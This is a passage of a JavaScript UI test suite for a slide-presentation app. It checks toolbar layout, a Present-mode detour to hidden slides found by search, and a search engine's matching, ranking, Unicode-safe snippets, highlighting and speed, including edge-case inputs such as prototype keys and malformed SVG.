      const extra = _tbButtons().filter((b) => b.getAttribute("aria-label") && b.dataset.testid !== "story-preview");
      if (extra.length) throw new Error(`aria-label set on a labelled button: ${extra.map((b) => b.getAttribute("aria-label")).join(",")}`);
      if (!_tbOneRow()) throw new Error("toolbar is not one row at 2400 px");
    });
  }},
  { name: "narrower toolbar: icons use compact padding, still one row that fits", fn: async () => {
    await _tbAtWidth(360, async (el) => {
      if (!_tbOneRow()) throw new Error(`toolbar wraps or overflows at 360 px (scrollWidth ${el.scrollWidth}, clientWidth ${el.clientWidth})`);
      if (_tbButtons().some((b) => b.querySelector("span"))) throw new Error("a label is still shown at 360 px");
      const pad = getComputedStyle(_tbButtons()[0]).paddingLeft;
      if (pad !== "6px") throw new Error(`icon buttons do not use compact padding at 360 px (padding-left ${pad})`);
    });
  }},
]);

// v13.79 Present detour: while typing, Ctrl+E search lists hidden slides (and
// matches hidden-block text); a jump shows the hidden slide with no slide
// number. v13.84: arrows move on (the Back bar stays); Back or Esc return to
// the slide that was left; Present stays.
const _pdSel = () => _hooks().getSelection();
const _pdOnSlide = (t) => _$$("[data-block-type]").some((el) => (el.textContent || "").includes(t));
const _pdSame = (a, b) => !!a && !!b && a.itemId === b.itemId && a.slideIdx === b.slideIdx;
// Make the slide after the first one hidden, with a hidden block that holds the
// search word, then go back to the first slide. Returns the history mark.
const _pdPrepare = async () => {
  const past = _hooks().getHistoryCounts().past;
  const s0 = _pdSel();
  if (!s0) throw new Error("no module selected");
  document.activeElement?.blur?.();
  _key("ArrowRight");
  await _waitFor(() => { const s = _pdSel(); return s && s.itemId === s0.itemId && s.slideIdx === s0.slideIdx + 1; }, 1500)
    .catch(() => { throw new Error("the first module needs 2 or more slides"); });
  _hooks().injectBlocks([{ type: "heading", text: "PDBACKUP heading" }, { type: "text", text: "secret zqxdetour token", hidden: true }], { hidden: true });
  await _wait(150);
  document.activeElement?.blur?.();
  _key("ArrowLeft");
  await _waitFor(() => _pdSame(_pdSel(), s0), 1500);
  return past;
};
const _pdEnterPresent = async () => { document.activeElement?.blur?.(); _key("f"); await _waitFor(() => !_$("header"), 2000); await _wait(150); };
// Open the Present TOC, type the word, and jump to the detour row.
const _pdJump = async (checkEmpty) => {
  _key("e", { ctrlKey: true });
  await _waitFor(_hfeTocOpen, 2000);
  await _wait(150);
  if (checkEmpty && _$("[data-testid='toc-detour-section']")) throw new Error("hidden slides are listed with an empty search");
  _type(_$("input[placeholder^='Search slides']"), "zqxdetour");
  const row = await _waitFor(() => _$("[data-testid='toc-detour-row']"), 1500).catch(() => { throw new Error("search did not list the hidden slide"); });
  if (checkEmpty && !row.querySelector("[data-testid='toc-hidden-block']")) throw new Error("a hidden-block match has no HIDDEN BLOCK tag");
  _click(row);
  await _waitFor(() => _pdOnSlide("PDBACKUP"), 1500).catch(() => { throw new Error("the jump did not show the hidden slide"); });
  await _wait(400); // the hidden-slide auto-skip must not move off a detour
  if (!_pdOnSlide("PDBACKUP")) throw new Error("Present moved off the detour slide by itself");
  document.activeElement?.blur?.();
};
uiSuite("present-detour-search", [
  { name: "D1: hidden slide found only while typing; jump shows it with no number; Presenter view shows the detour; an arrow moves on, Back returns", fn: async () => {
    let past = null;
    try {
      past = await _pdPrepare();
      await _pdEnterPresent();
      const before = _pdSel();
      await _pdJump(true);
      if (_slideCounterEl()) throw new Error("the detour slide shows a slide number");
      _key("s");
      await _waitFor(() => _$("[data-testid='presenter-detour']"), 1500).catch(() => { throw new Error("Presenter view shows no detour cue"); });
      _key("s");
      await _waitFor(() => !_$("[data-testid='presenter-view']"), 1500);
      document.activeElement?.blur?.();
      _key("ArrowRight");
      await _waitFor(() => !_pdOnSlide("PDBACKUP") && !_pdSame(_pdSel(), before), 1500).catch(() => { throw new Error("ArrowRight did not move on from the hidden slide"); });
      if (!_$("[data-testid='detour-bar']")) throw new Error("the Back bar closed when an arrow moved on");
      _click("[data-testid='detour-back']");
      await _waitFor(() => _pdSame(_pdSel(), before), 1500).catch(() => { throw new Error("Back did not return to the slide the detour left"); });
      if (_pdOnSlide("PDBACKUP")) throw new Error("the hidden slide is still on screen after the return");
      if (_$("header")) throw new Error("the return left Present");
    } finally { await _exitFullscreen(); if (past != null) await _mrdUndoTo(past); }
  }},
  { name: "D2: Esc on a detour returns to the slide that was left and keeps Present", fn: async () => {
    let past = null;
    try {
      past = await _pdPrepare();
      await _pdEnterPresent();
      const before = _pdSel();
      await _pdJump(false);
      _key("Escape");
      await _waitFor(() => _pdSame(_pdSel(), before), 1500).catch(() => { throw new Error("Esc did not return to the slide the detour left"); });
      await _wait(200);
      if (_$("header")) throw new Error("Esc on a detour left Present");
    } finally { await _exitFullscreen(); if (past != null) await _mrdUndoTo(past); }
  }},
], { setup: _selectFirstModule });

// v13.81 shared search engine (pure): matchSlide / searchDeck / splitHighlight.
const _seEq = (got, want, what) => { const g = JSON.stringify(got), w = JSON.stringify(want); if (g !== w) throw new Error(`${what}: got ${g}, want ${w}`); };
const _seLoneSurrogate = /[\uD800-\uDBFF](?![\uDC00-\uDFFF])|(?<![\uD800-\uDBFF])[\uDC00-\uDFFF]/;
const _seH = (text) => ({ type: "heading", text });
const _seT = (text, extra) => ({ type: "text", text, ...(extra || {}) });
const _sePick = (m) => m && { kind: m.kind, area: m.area, block: m.block, hiddenBlock: m.hiddenBlock };
uiSuite("search-engine", [
  { name: "SE1: title, visible block, hidden block, no match, case and whitespace", fn: async () => {
    const s = { blocks: [_seH("Alpha Tools"), _seT("find me here"), _seT("secret word", { hidden: true }), _seT("dup hidden", { hidden: true }), _seT("dup shown")] };
    const t = matchSlide(s, 0, "tool", null);
    _seEq([t.title, t.snippet, t.kind, t.block], ["Alpha Tools", null, "title", -1], "title match");
    _seEq(_sePick(matchSlide(s, 0, "find me", null)), { kind: "block", area: "blocks", block: 1, hiddenBlock: false }, "visible block");
    _seEq(_sePick(matchSlide(s, 0, "secret", null)), { kind: "hidden-block", area: "blocks", block: 2, hiddenBlock: true }, "hidden block");
    _seEq(_sePick(matchSlide(s, 0, "dup", null)), { kind: "block", area: "blocks", block: 4, hiddenBlock: false }, "visible text before hidden text");
    if (matchSlide(s, 0, "absent", null) !== null) throw new Error("no-match is not null");
    if (!matchSlide(s, 0, "find me", null).snippet.includes("find me")) throw new Error("snippet misses the hit");
    const lanes = [{ id: "l", items: [{ id: "a", title: "A", order: 1, slides: [s] }] }];
    _seEq(searchDeck(lanes, "  FIND ME  ", null).map((r) => [r.key, r.kind, r.renderIdx]), [["a:0", "block", 1]], "upper case + spaces");
    _seEq(searchDeck(lanes, "   ", null), [], "blank query");
    _seEq(searchDeck(null, "x", null), [], "no lanes");
    const st = { title: "Plain slide title zqx", blocks: [_seT("x")] };
    _seEq([matchSlide(st, 0, "zqx", null).block, searchDeck([{ id: "l", items: [{ id: "b", title: "B", slides: [st] }] }], "zqx", null)[0].renderIdx], [-1, -1], "slide.title string: no block");
  }},
  { name: "SE2: special characters and emoji match literally and never throw", fn: async () => {
    for (const q of ["(", "[", "*", "\\", "<", ">", "&", "\"", "a(b", "[x]", "<b>", "&amp;", "🚀", "$&", "$1"]) {
      const s = { blocks: [_seH("H"), _seT(`pre ${q} post`)] };
      const m = matchSlide(s, 0, q.toLowerCase(), null);
      if (!m || m.kind !== "block") throw new Error(`no literal match for ${JSON.stringify(q)}`);
      if (!m.snippet.includes(q)) throw new Error(`snippet lost ${JSON.stringify(q)}`);
      if (matchSlide({ blocks: [_seH("H"), _seT("plain text")] }, 0, q.toLowerCase(), null) !== null) throw new Error(`false match for ${JSON.stringify(q)}`);
      const parts = splitHighlight(`pre ${q} post`, q.toLowerCase());
      _seEq(parts.filter((p) => p.hit).map((p) => p.t), [q], `highlight of ${JSON.stringify(q)}`);
    }
    for (const q of [".", ".*", "a|b", "^", "$"]) if (matchSlide({ blocks: [_seH("H"), _seT("abc")] }, 0, q, null) !== null) throw new Error(`regex semantics for ${q}`);
    const a = matchSlide({ blocks: [_seH("H"), _seT("🚀".repeat(20) + "a" + "needle" + "b" + "🚀".repeat(30))] }, 0, "needle", null);
    if (_seLoneSurrogate.test(a.snippet)) throw new Error("snippet cuts a surrogate pair: " + JSON.stringify(a.snippet));
  }},
  { name: "SE3: column text (L / R) is found with the canvas render index; nested text gives the top-level block", fn: async () => {
    const cols = { layout: "cols", blocks: [_seH("Cols")], L: [_seT("left one"), _seT("left two")], R: [_seT("right one")] };
    _seEq(_sePick(matchSlide(cols, 0, "left two", null)), { kind: "block", area: "L", block: 1, hiddenBlock: false }, "L match");
    _seEq(_sePick(matchSlide(cols, 0, "right one", null)), { kind: "block", area: "R", block: 0, hiddenBlock: false }, "R match");
    if (!matchPresentSlide(cols, 0, "right one")) throw new Error("Present does not find column text");
    const lanes = [{ id: "l", items: [{ id: "c", title: "C", slides: [cols, { blocks: [_seH("N"), _seT("x")], L: [_seT("stray left")] }] }] }];
    _seEq(searchDeck(lanes, "left two", null).map((r) => r.renderIdx), [2], "L render index");
    _seEq(searchDeck(lanes, "right one", null).map((r) => r.renderIdx), [3], "R render index");
    _seEq(searchDeck(lanes, "stray left", null).map((r) => r.renderIdx), [-1], "L on a non-cols slide: no index");
    _seEq([searchRenderIndex(cols, "X", 0), searchRenderIndex(cols, "L", -1), searchRenderIndex(cols, "blocks", "1"), searchRenderIndex(null, "R", 0)], [-1, -1, -1, -1], "inexact mapping");
    const nested = { blocks: [_seH("N"), { type: "grid", items: [{ title: "t", body: [{ text: "deep nested word" }] }] }] };
    _seEq(_sePick(matchSlide(nested, 0, "nested word", null)), { kind: "block", area: "blocks", block: 1, hiddenBlock: false }, "nested");
  }},
  { name: "SE4: notes and section names only with their option; empty section gives no row; tree order", fn: async () => {
    const s = { blocks: [_seH("Has notes")], notes: "speaker zqxnote here" };
    if (matchSlide(s, 0, "zqxnote", null) !== null || matchPresentSlide(s, 0, "zqxnote") !== null) throw new Error("notes found without the option");
    _seEq(_sePick(matchSlide(s, 0, "zqxnote", { notes: true })), { kind: "notes", area: null, block: -1, hiddenBlock: false }, "notes on");
    const lanes = [
      { id: "l1", items: [
        { id: "b", title: "Second zqxsec", order: 2, slides: [{ blocks: [_seH("B0")], hidden: true }] },
        { id: "a", title: "First zqxsec", order: 1, slides: [{ blocks: [_seH("A0")] }, s] },
        { id: "e", title: "Empty zqxsec", order: 3, slides: [] },
      ] },
      { id: "l2", collapsed: true, items: [{ id: "c", title: "Other", order: 1, slides: [{ blocks: [_seH("zqxsec in C")] }] }] },
    ];
    _seEq(searchDeck(lanes, "zqxsec", null).map((r) => r.key), ["c:0"], "sections off");
    _seEq(searchDeck(lanes, "zqxsec", { sections: true }).map((r) => [r.key, r.kind, r.hiddenSlide, r.collapsedLane]),
      [["c:0", "title", false, true], ["a:0", "section", false, false], ["b:0", "section", true, false]], "sections on: slide title first, then equal sections in tree order");
    _seEq(searchDeck(lanes, "zqxnote", null), [], "deck notes off");
    _seEq(searchDeck(lanes, "zqxnote", { notes: true }).map((r) => [r.key, r.kind, r.renderIdx]), [["a:1", "notes", -1]], "deck notes on");
  }},
  { name: "SE5: deep nesting, prototype keys, data: strings and skip keys never match", fn: async () => {
    let deep = { text: "zqxdeep" }; for (let i = 0; i < 20; i++) deep = { child: deep };
    const shallow = { type: "card", body: { inner: { text: "zqxshallow" } } };
    const s = { blocks: [_seH("H"), deep, shallow] };
    if (matchSlide(s, 0, "zqxdeep", null) !== null) throw new Error("text past the depth cap matched");
    if (!matchSlide(s, 0, "zqxshallow", null)) throw new Error("text inside the depth cap not found");
    const parsed = JSON.parse('{"blocks":[{"type":"heading","text":"H"},{"type":"text","text":"x","__proto__":{"t":"zqxproto"},"constructor":"zqxctor","prototype":"zqxproto2"}]}');
    for (const q of ["zqxproto", "zqxctor", "zqxproto2"]) if (matchSlide(parsed, 0, q, null) !== null) throw new Error(`prototype key matched: ${q}`);
    if (({}).t !== undefined) throw new Error("Object.prototype was changed");
    const inh = Object.assign(Object.create({ text: "zqxinherited" }), { type: "text" });
    if (matchSlide({ blocks: [_seH("H"), inh] }, 0, "zqxinherited", null) !== null) throw new Error("inherited key matched");
    const media = { blocks: [_seH("H"), { type: "image", src: "zqxsrc", alt: "data:zqxdata", color: "zqxcolor", href: "zqxhref", style: { color: "zqxstyle" }, comments: [{ text: "zqxcomment" }] }] };
    for (const q of ["zqxsrc", "zqxdata", "zqxcolor", "zqxhref", "zqxstyle", "zqxcomment"]) if (matchSlide(media, 0, q, null) !== null) throw new Error(`skip key matched: ${q}`);
  }},
  { name: "SE6: splitHighlight keeps the text and case; a length change (U+0130) maps back to the original; surrogate cuts give no highlight", fn: async () => {
    const chk = (text, q, want, what) => {
      const parts = splitHighlight(text, q);
      _seEq(parts.map((p) => (p.hit ? "[" + p.t + "]" : p.t)).join(""), want, what);
      if (parts.map((p) => p.t).join("") !== (typeof text === "string" ? text : "")) throw new Error(`${what}: text changed`);
      if (parts.some((p) => _seLoneSurrogate.test(p.t))) throw new Error(`${what}: a part cuts a surrogate pair`);
    };
    chk("abc", "x", "abc", "no hit");
    chk("Hello World", "world", "Hello [World]", "one hit, case kept");
    chk("aXbXc", "x", "a[X]b[X]c", "many");
    chk("abab", "ab", "[ab][ab]", "adjacent, start and end");
    chk("aaa", "aa", "[aa]a", "non-overlapping");
    chk("", "x", "", "empty text");
    chk(null, "x", "", "non-string text");
    chk("abc", "", "abc", "empty query");
    chk("İstanbul İzmir", "stanbul", "İ[stanbul] İzmir", "U+0130 length change: hit placed in the original");
    chk("İstanbul İzmir", "istanbul", "[İstanbul] İzmir", "U+0130 folds to i: whole word");
    if (!matchSlide({ blocks: [_seH("H"), _seT("İstanbul trip")] }, 0, "stanbul", null)) throw new Error("U+0130 text: the match must still count");
    chk("😀😁", "\uDE00", "😀😁", "lone low surrogate query");
    chk("x😀y", "😀", "x[😀]y", "emoji hit");
    const many = splitHighlight("a".repeat(1000), "a");
    if (many.filter((p) => p.hit).length !== 50 || many.map((p) => p.t).join("") !== "a".repeat(1000)) throw new Error("maxHits cap");
  }},
  { name: "SE7: a 100 000-char string is searched; the snippet stays short; under 50 ms", fn: async () => {
    const long = "lorem ipsum ".repeat(8400) + "zqxneedle tail";
    const s = { blocks: [_seH("H"), _seT(long)] };
    const t0 = performance.now();
    const m = matchSlide(s, 0, "zqxneedle", null);
    const parts = splitHighlight(m.snippet, "zqxneedle");
    const ms = performance.now() - t0;
    if (!m || !m.snippet.includes("zqxneedle")) throw new Error("needle not found");
    if (m.snippet.length > 24 + 9 + 36 + 2) throw new Error("snippet too long: " + m.snippet.length);
    if (parts.filter((p) => p.hit).length !== 1) throw new Error("snippet highlight");
    if (ms > 50) throw new Error(`long string took ${ms.toFixed(1)} ms`);
  }},
  { name: "SE8: 500-slide deck: one search under 50 ms", fn: async () => {
    const lanes = [];
    for (let l = 0; l < 5; l++) {
      const items = [];
      for (let it = 0; it < 10; it++) {
        const slides = [];
        for (let k = 0; k < 10; k++) {
          const n = (l * 10 + it) * 10 + k;
          slides.push({ layout: k % 3 === 0 ? "cols" : undefined, blocks: [_seH(`Slide ${n} heading`), _seT(`Body text of slide ${n} with several words in it`), { type: "bullets", items: [`point one ${n}`, `point two ${n}`, { text: `point three ${n}` }] }],
            L: k % 3 === 0 ? [_seT(`left col ${n}`)] : undefined, R: k % 3 === 0 ? [_seT(`right col ${n}`)] : undefined, notes: `notes ${n}` });
        }
        if (l === 4 && it === 9) slides[9].blocks.push(_seT("zqxlastone"));
        items.push({ id: `i${l}-${it}`, title: `Section ${l}-${it}`, order: it, slides });
      }
      lanes.push({ id: `l${l}`, items });
    }
    searchDeck(lanes, "warm", { notes: true, sections: true });
    let worst = 0, rows = null, rare = null;
    for (const q of ["point", "zqxlastone", "no such text at all"]) {
      const t0 = performance.now();
      const r = searchDeck(lanes, q, { notes: true, sections: true });
      worst = Math.max(worst, performance.now() - t0);
      if (q === "point") rows = r; if (q === "zqxlastone") rare = r;
    }
    if (rows.length !== 500) throw new Error("expected 500 rows for a common word, got " + rows.length);
    _seEq(rare.map((r) => r.key), ["i4-9:9"], "rare word");
    if (worst > 50) throw new Error(`500-slide search took ${worst.toFixed(1)} ms (bound 50 ms)`);
  }},
  // Review fix F1: search reads prose only. Every key of the block and slide
  // allowlists has a class (prose = searched, else skipped), so a new field
  // fails here until it gets one.
  { name: "SE9: every SAFE_BLOCK_KEYS / SAFE_SLIDE_KEYS key is classified as prose or skipped, and the walk obeys it", fn: async () => {
    const both = [...SEARCH_PROSE_KEYS].filter((k) => PRESENT_SEARCH_SKIP.has(k));
    if (both.length) throw new Error("keys in both the prose set and the skip set: " + both.join(", "));
    const nb = [...SAFE_BLOCK_KEYS].filter((k) => !SEARCH_PROSE_KEYS.has(k) && !PRESENT_SEARCH_SKIP.has(k));
    if (nb.length) throw new Error("unclassified block keys (add each to SEARCH_PROSE_KEYS or PRESENT_SEARCH_SKIP): " + nb.join(", "));
    const ns = [...SAFE_SLIDE_KEYS].filter((k) => SEARCH_SLIDE_KEYS.prose.has(k) === SEARCH_SLIDE_KEYS.skip.has(k));
    if (ns.length) throw new Error("slide keys with no class or two classes (SEARCH_SLIDE_KEYS): " + ns.join(", "));
    for (const k of SAFE_BLOCK_KEYS) {
      const m = matchSlide({ blocks: [_seH("H"), { type: "text", [k]: "zqxkeyval" }] }, 0, "zqxkeyval", null);
      if (PRESENT_SEARCH_SKIP.has(k) ? m !== null : !m) throw new Error(`block key ${k}: ${m ? "matched" : "not found"}`);
    }
  }},
  { name: "SE10: SVG markup, colour and icon values never match; prose of every block type is found", fn: async () => {
    const svg = { blocks: [_seH("Logo"), { type: "svg", markup: "<svg xmlns=\"http://www.w3.org/2000/svg\" viewBox=\"0 0 48 48\"><path d=\"M0 0\" stroke=\"#fff\"/></svg>", caption: "zqxcap" }] };
    for (const q of ["viewbox", "path", "stroke", "svg", "xmlns", "www.w3.org", "48 48"]) if (matchSlide(svg, 0, q, null) !== null) throw new Error(`SVG markup matched: ${q}`);
    if (!matchSlide(svg, 0, "zqxcap", null)) throw new Error("SVG caption not found");
    const paint = { blocks: [_seH("C"), { type: "callout", text: "note", border: "#818cf850", borderColor: "#818cf8", bg: "#818cf820", iconColor: "#818cf8", titleSize: "zqxsize" }] };
    for (const q of ["#818cf8", "818cf8", "zqxsize"]) if (matchSlide(paint, 0, q, null) !== null) throw new Error(`style value matched: ${q}`);
    const nested = { blocks: [_seH("N"), { type: "flow", items: [{ icon: "zqxicon", color: "#123abc", iconBg: "#123abc", label: "go" }] }, { type: "icon", name: "zqxname", label: "lbl" }] };
    for (const q of ["zqxicon", "#123abc", "zqxname"]) if (matchSlide(nested, 0, q, null) !== null) throw new Error(`non-prose value matched: ${q}`);
    const w = "zqxprose";
    const cases = [
      ["heading", { text: w }], ["text", { text: w }], ["bullets", { items: ["a", { text: w, icon: "Zap" }] }], ["image", { caption: w }],
      ["code", { text: w }], ["grid", { cols: 2, items: [{ blocks: [{ type: "text", text: w }] }] }], ["callout", { title: w }],
      ["metric", { value: w }], ["quote", { author: w }], ["badge", { text: w }], ["icon", { name: "Zap", label: w }],
      ["icon-row", { items: [{ icon: "Zap", title: w }] }], ["flow", { items: [{ label: "x", sublabel: w }], gateLabel: "g" }],
      ["table", { headers: ["h"], rows: [["a", w]] }], ["progress", { items: [{ label: w, value: 50 }] }], ["steps", { items: [{ title: w }] }],
      ["tag-group", { items: [{ text: w }] }], ["timeline", { items: [{ date: w }] }], ["svg", { markup: "<svg viewBox=\"0 0 1 1\"/>", caption: w }],
      ["comparison", { items: [{ title: "a", items: [w] }, { title: "b", items: [] }] }], ["funnel", { items: [{ label: "x", drop: w }] }],
      ["cycle", { centerSub: w }], ["number-row", { items: [{ value: w }] }], ["matrix", { quadrants: [{ title: "q", items: [w] }] }],
      ["checklist", { items: [{ text: w, status: "done" }] }],
    ];
    for (const [type, f] of cases) {
      const m = matchSlide({ blocks: [_seH("H"), { type, ...f }] }, 0, w, null);
      if (!m || m.kind !== "block" || m.block !== 1) throw new Error(`prose of a ${type} block not found`);
    }
  }},
  { name: "SE10b: visible SVG <text> content is found (tspan, entities, hidden, nested); tags, attributes and title are not", fn: async () => {
    const mk = "<svg viewBox=\"0 0 9 9\"><title>zqxtitle</title><text x=\"1\" class=\"zqxattr\">Revenue <tspan>Q3</tspan><tspan x=\"1\">Growth &amp; Risk &#x2192; up</tspan></text><textPath>zqxnotext</textPath><text/><TEXT>Upper Case</TEXT></svg>";
    const s = { blocks: [_seH("H"), { type: "svg", markup: mk }] };
    for (const q of ["revenue q3", "q3 growth", "growth & risk → up", "upper case"]) _seEq(_sePick(matchSlide(s, 0, q, null)), { kind: "block", area: "blocks", block: 1, hiddenBlock: false }, `svg text ${q}`);
    for (const q of ["zqxtitle", "zqxattr", "tspan", "viewbox", "&amp;"]) if (matchSlide(s, 0, q, null) !== null) throw new Error(`svg non-text matched: ${q}`);
    _seEq(_sePick(matchSlide({ blocks: [_seH("H"), { type: "svg", hidden: true, markup: "<svg><text>zqxhid</text></svg>" }] }, 0, "zqxhid", null)), { kind: "hidden-block", area: "blocks", block: 1, hiddenBlock: true }, "hidden svg");
    _seEq(_sePick(matchSlide({ blocks: [_seH("H"), { type: "grid", items: [{ blocks: [{ type: "svg", markup: "<svg><text>zqxgrid</text></svg>" }] }] }] }, 0, "zqxgrid", null)), { kind: "block", area: "blocks", block: 1, hiddenBlock: false }, "svg in grid");
    _seEq(svgSearchText("<svg><text>İİİ a</text><text>Beta</text><text>Gamma</text></svg>"), "İİİ a Beta Gamma", "lower case that changes the length keeps offsets");
    for (const bad of [null, 5, "<text", "<text>open", "<svg><text>a &#0; &#xD800; &#x110000; b</text></svg>"]) svgSearchText(bad);
    const big = "<text>" + "<".repeat(300000);
    const t0 = performance.now(); svgSearchText(big); svgSearchText("<text>x".repeat(40000));
    svgSearchText("<text>" + "<".repeat(150000) + "</text>"); svgSearchText("<text>" + "<!--".repeat(40000) + "</text>");
    if (performance.now() - t0 > 50) throw new Error("svgSearchText is slow on hostile input");
  }},
  { name: "SE10c: results rank by relevance: title > heading > many hits > one hit > part word > notes > hidden; ties keep tree order", fn: async () => {
    const sl = (id, s) => ({ id, title: id, order: 0, slides: [s] });
    const items = [
      sl("notes", { blocks: [_seH("A")], notes: "zqxr" }),
      sl("hidden", { blocks: [_seH("B"), _seT("zqxr", { hidden: true })] }),
      sl("one", { blocks: [_seH("C"), _seT("one zqxr")] }),
      sl("tie", { blocks: [_seH("D"), _seT("one zqxr")] }),
      sl("many", { blocks: [_seH("E"), _seT("zqxr zqxr zqxr"), { type: "bullets", items: ["zqxr"] }] }),
      sl("part", { blocks: [_seH("F"), _seT("azqxrb")] }),
      sl("head", { blocks: [_seT("intro"), _seH("About zqxr")] }),
      sl("title", { blocks: [_seH("zqxr"), _seT("x")] }),
    ];
    _seEq(searchDeck([{ id: "l", items }], "zqxr", { notes: true }).map((r) => r.sectionId),
      ["title", "head", "many", "one", "tie", "part", "notes", "hidden"], "rank order");
    _seEq([searchHitScore("zqxr", "zqxr"), searchHitScore("zqxrs", "zqxr"), searchHitScore("azqxr", "zqxr"), searchHitScore("a".repeat(50), "a")], [2, 1.5, 1, 10.5], "hit score (10-hit cap)");
    const two = [
      { id: "x", title: "X", order: 1, slides: [{ blocks: [_seH("X0"), _seT("zqxg")] }, { blocks: [_seH("zqxg")] }] },
      { id: "y", title: "Y", order: 2, slides: [{ blocks: [_seH("Y0"), _seT("zqxg")] }, { blocks: [_seH("zqxg")] }] },
      { id: "z", title: "Z", order: 3, slides: [{ blocks: [_seH("Z0"), _seT("zqxg zqxg zqxg zqxg zqxg")] }] },
    ];
    _seEq(searchDeck([{ id: "l", items: two }], "zqxg", null).map((r) => r.key), ["x:1", "x:0", "y:1", "y:0", "z:0"], "grouped by section, equal sections in tree order");
    const cm = [
      { id: "far", title: "F", order: 0, slides: [{ blocks: [_seH("Mode and code"), _seT("Pick a mode. Code, code, code.")] }] },
      { id: "md", title: "M", order: 1, slides: [{ blocks: [_seH("Other"), _seT("Try **Code**-mode today")] }] },
    ];
    _seEq(searchDeck([{ id: "l", items: cm }], "code mode", null).map((r) => r.sectionId), ["md", "far"], "exact phrase through markdown first; a stop mark breaks a phrase");
    const pt = [
      { id: "acc", title: "A", order: 0, slides: [{ blocks: [_seH("Código fonte"), _seT("INFORMAÇÃO")] }] },
      { id: "nfd", title: "N", order: 1, slides: [{ blocks: [_seH("Outro"), _seT("o código")] }] },
    ];
    _seEq(searchDeck([{ id: "l", items: pt }], "CODIGO", null).map((r) => r.sectionId), ["acc", "nfd"], "accents fold both ways (NFC and NFD text)");
    _seEq(searchDeck([{ id: "l", items: pt }], "informacao", null).map((r) => r.sectionId), ["acc"], "accent-free query finds accented text");
    _seEq(splitHighlight("o código", "código").map((p) => (p.hit ? "[" + p.t + "]" : p.t)).join(""), "o [código]", "highlight keeps the original NFD text");
  }},
  { name: "SE10d: several words match a slide that holds every word in any field; quotes keep the exact phrase; rank phrase > one field > spread", fn: async () => {
    const spread = { blocks: [_seH("Skill library"), _seT("intro"), { type: "bullets", items: ["Agent runtime"] }] };
    _seEq(_sePick(matchSlide(spread, 0, "skill agent", null)), { kind: "block", area: "blocks", block: 2, hiddenBlock: false }, "spread: title + block");
    _seEq(_sePick(matchSlide(spread, 0, "agent   skill", null)), { kind: "block", area: "blocks", block: 2, hiddenBlock: false }, "spread: any word order");
    if (matchSlide(spread, 0, "\"skill agent\"", null) !== null) throw new Error("quoted phrase matched spread words");
    if (matchSlide(spread, 0, "skill zqxnone", null) !== null) throw new Error("matched with a missing word");
    const sp2 = { blocks: [_seH("H"), _seT("our skill set"), _seT("agent loop")] };
    _seEq(_sePick(matchSlide(sp2, 0, "skill agent", null)), { kind: "block", area: "blocks", block: 1, hiddenBlock: false }, "spread over blocks: first field with most words");
    _seEq(_sePick(matchSlide({ blocks: [_seH("H"), _seT("a skill"), _seT("agent", { hidden: true })] }, 0, "skill agent", null)), { kind: "hidden-block", area: "blocks", block: 2, hiddenBlock: true }, "word only in a hidden block");
    const nt = { blocks: [_seH("H"), _seT("a skill")], notes: "the agent" };
    if (matchSlide(nt, 0, "skill agent", null) !== null) throw new Error("notes searched with notes off");
    _seEq(_sePick(matchSlide(nt, 0, "skill agent", { notes: true })), { kind: "notes", area: null, block: -1, hiddenBlock: false }, "word only in notes");
    _seEq(_sePick(matchSlide({ blocks: [_seH("H"), _seT("skill and agent")] }, 0, "\"skill and agent\"", null)), { kind: "block", area: "blocks", block: 1, hiddenBlock: false }, "quoted phrase");
    _seEq(searchTerms("a b c d e f g h i j"), ["a", "b", "c", "d", "e", "f", "g", "h"], "max 8 terms");
    _seEq([searchTerms("\"\""), searchTerms("\""), searchTerms("a a")], [["\"\""], ["\""], ["a"]], "quote edge cases + dedupe");
    _seEq(splitHighlight("Skill and Agent", "skill agent").map((p) => (p.hit ? "[" + p.t + "]" : p.t)).join(""), "[Skill] and [Agent]", "highlight each word");
    _seEq(splitHighlight("ab abc", "ab abc").map((p) => (p.hit ? "[" + p.t + "]" : p.t)).join(""), "[ab] [abc]", "longest word wins a tie");
    const items = [
      { id: "spread", title: "S1", order: 0, slides: [spread] },
      { id: "one", title: "S2", order: 1, slides: [{ blocks: [_seH("H"), _seT("agent with a skill")] }] },
      { id: "phrase", title: "S3", order: 2, slides: [{ blocks: [_seH("H"), _seT("the skill agent")] }] },
      { id: "sec", title: "Agent Skill Lab", order: 3, slides: [{ blocks: [_seH("Other")] }] },
    ];
    _seEq(searchDeck([{ id: "l", items }], "skill agent", { sections: true }).map((r) => [r.sectionId, r.kind]),
      [["phrase", "block"], ["one", "block"], ["spread", "block"], ["sec", "section"]], "rank: phrase > one field > spread; section name with all words");
  }},
  // Review fix F2: toLowerCase can change the length (U+0130 -> 2 units), so
  // an offset in the lower-case text is not an offset in the original.
  { name: "SE11: the snippet keeps the match when lower case changes the length, before or after the hit; no throw, no cut pair", fn: async () => {
    const snip = (t, q) => matchSlide({ blocks: [_seH("H"), _seT(t)] }, 0, q, null).snippet;
    const a = snip("İ".repeat(60) + " qqz " + "x".repeat(60), "qqz");
    if (!a.includes("qqz")) throw new Error("length change before the hit: " + JSON.stringify(a));
    const b = snip("x".repeat(60) + " qqz " + "İ".repeat(60), "qqz");
    if (!b.includes("qqz")) throw new Error("length change after the hit: " + JSON.stringify(b));
    const c = snip("a".repeat(50) + "İ".repeat(10) + "İQQZ" + "b".repeat(50), "i̇qqz");
    if (!c.includes("İQQZ")) throw new Error("hit that holds the long char: " + JSON.stringify(c));
    const d = snip("🚀İ".repeat(30) + "qqz" + "İ🚀".repeat(30), "qqz");
    if (!d.includes("qqz") || _seLoneSurrogate.test(d)) throw new Error("emoji + long char: " + JSON.stringify(d));
    let seed = 7; const rnd = (n) => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed % n; };
    const parts = ["İ", "🚀", "a", "B", " ", "ß", "Σ", "ǅ", "x"];
    for (let i = 0; i < 300; i++) {
      let t = ""; const n = 1 + rnd(120); for (let j = 0; j < n; j++) t += parts[rnd(parts.length)];
      const cps = Array.from(t), s = rnd(cps.length), q = cps.slice(s, s + 1 + rnd(4)).join("").toLowerCase().trim();
      if (!q || !t.replace(/\s+/g, " ").toLowerCase().includes(q)) continue; // only inputs that match (as matchSlide checks first)
      const out = searchSnippet(t, q);
      if (!out.toLowerCase().includes(q)) throw new Error(`snippet lost ${JSON.stringify(q)} in ${JSON.stringify(t)}: ${JSON.stringify(out)}`);
      if (_seLoneSurrogate.test(out)) throw new Error("cut surrogate pair: " + JSON.stringify(out));
    }
  }},
]);

// v13.81 Present search keyboard model: first result selected, Up/Down stop at
// the ends, Enter opens the selected row (detour rows too), count line, the
// selected row looks different from the current-slide row, Esc clears then closes.
